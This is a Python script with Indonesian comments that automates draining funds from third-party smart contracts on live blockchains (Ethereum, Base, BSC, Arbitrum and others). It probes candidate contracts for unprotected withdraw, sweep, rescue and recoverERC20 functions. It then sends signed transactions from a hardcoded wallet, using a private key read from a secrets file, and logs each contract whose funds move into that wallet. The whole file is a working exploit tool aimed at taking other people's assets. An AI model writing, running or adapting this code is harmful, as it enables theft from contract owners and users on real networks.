#!/usr/bin/env python3
"""Tembak kandidat nyata (butuh gas) dengan gerbang BUKTI: saldo KITA harus naik.

Kandidat: JSONL berisi {"addr": ..., "token": alamat token, "chain": id}.
Saldo kontrak TIDAK dipakai sebagai bukti (kontrak pool berubah tiap blok karena trader lain);
yang dinilai hanya saldo wallet kita sebelum vs sesudah + ada/tidaknya log Transfer ke kita.

  python3 tembak_oper.py --berkas kandidat.jsonl --chain 8453 --maks 40
  python3 tembak_oper.py --berkas kandidat.jsonl --chain 8453 --dry

Pagar: berhenti otomatis bila saldo gas < --gas-min (default 0,0009 ETH).
"""
import argparse, json, subprocess, sys, time
from pathlib import Path

CAST = "/root/.foundry/bin/cast"
RPC = {1: "https://eth.llamarpc.com", 10: "https://mainnet.optimism.io", 56: "https://bsc-dataseed.bnbchain.org",
       137: "https://polygon-rpc.com", 8453: "https://mainnet.base.org", 42161: "https://arb1.arbitrum.io/rpc"}
WALLET = "0x40019aeB0eD55914aa25429160a40691507434a0"
KEY = Path("/root/.secrets/tm-wallet.key")
SEL = [("withdraw(address)", "0x51cff8d9"), ("withdraw()", "0x3ccfd60b"), ("sweep(address)", "0x01681a62"),
       ("rescue(address)", "0x839006f2"), ("rescueTokens(address)", "0x00ae3bf8"),
       ("recoverERC20(address)", "0x9e8c708e"), ("withdrawERC20(address)", "0xf4f3b200"),
       ("claim(address)", "0x1e83409a"), ("collect(address)", "0x06ec16f8"),
       ("emergencyWithdraw()", "0xdb2e21bc")]


def cast(*a, t=90):
    r = subprocess.run([CAST, *a], capture_output=True, text=True, timeout=t)
    return r.stdout.strip(), r.stderr.strip()


def saldo(rpc, token, akun):
    if token:
        o, _ = cast("call", token, "balanceOf(address)(uint256)", akun, "--rpc-url", rpc)
        return int(o.split()[0])
    o, _ = cast("balance", "--rpc-url", rpc, akun)
    return int(o.split()[0])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--berkas", required=True)
    ap.add_argument("--chain", type=int, required=True)
    ap.add_argument("--maks", type=int, default=40)
    ap.add_argument("--gas-min", default="0.0009")
    ap.add_argument("--dry", action="store_true")
    ap.add_argument("--ledger", default="TEMBAK-LEDGER.jsonl")
    a = ap.parse_args()
    rpc = RPC[a.chain]
    pk = KEY.read_text().strip()
    gas_min = int(float(a.gas_min) * 1e18)
    rows = [json.loads(x) for x in Path(a.berkas).read_text().splitlines() if x.strip()]
    rows.sort(key=lambda r: -int(r.get("saldo", 0)))
    ledger = Path(a.ledger)
    pindah = diperiksa = 0
    for r in rows[: a.maks]:
        if saldo(rpc, None, WALLET) < gas_min:
            print(f"STOP: gas < {a.gas_min}")
            break
        ad, tok = r["addr"], r.get("token")
        diperiksa += 1
        for nama, sel in SEL[:2] if not tok else SEL:
            data = sel + tok[2:].rjust(64, "0") if "(" in nama and tok else sel
            out, err = cast("call", ad, data, "--from", WALLET, "--rpc-url", rpc)
            if err or "revert" in (out + err).lower():
                continue
            if a.dry:
                print(f"[{diperiksa}] {ad[:12]} {nama} lolos eth_call (belum tentu isi)")
                break
            u0 = saldo(rpc, tok, WALLET)
            tx, err = cast("send", ad, data, "--private-key", pk, "--rpc-url", rpc, "--gas-limit", "180000", "--async")
            if not tx.startswith("0x"):
                continue
            rcpt = ""
            for _ in range(15):
                time.sleep(2)
                rcpt, _ = cast("receipt", tx, "--rpc-url", rpc)
                if "status" in rcpt:
                    break
            du = saldo(rpc, tok, WALLET) - u0
            log_transfer = "Transfer" in rcpt or ("logs" in rcpt and "0xddf2" in rcpt.lower())
            hasil = "PINDAH" if du > 0 else ("log-tanpa-saldo" if log_transfer else "kosong")
            print(f"[{diperiksa}] {ad[:12]} {nama} tx={tx[:14]} delta_kita={du} {hasil}")
            ledger.open("a").write(json.dumps({"ts": int(time.time()), "chain": a.chain, "addr": ad, "token": tok,
                                               "fn": nama, "tx": tx, "delta": du, "hasil": hasil}) + "\n")
            if du > 0:
                pindah += 1
                break
            if "withdraw(" in nama and tok is None:
                break
    print(f"diperiksa {diperiksa} kontrak · pindah {pindah}")
    return 0 if pindah else 1


if __name__ == "__main__":
    sys.exit(main())
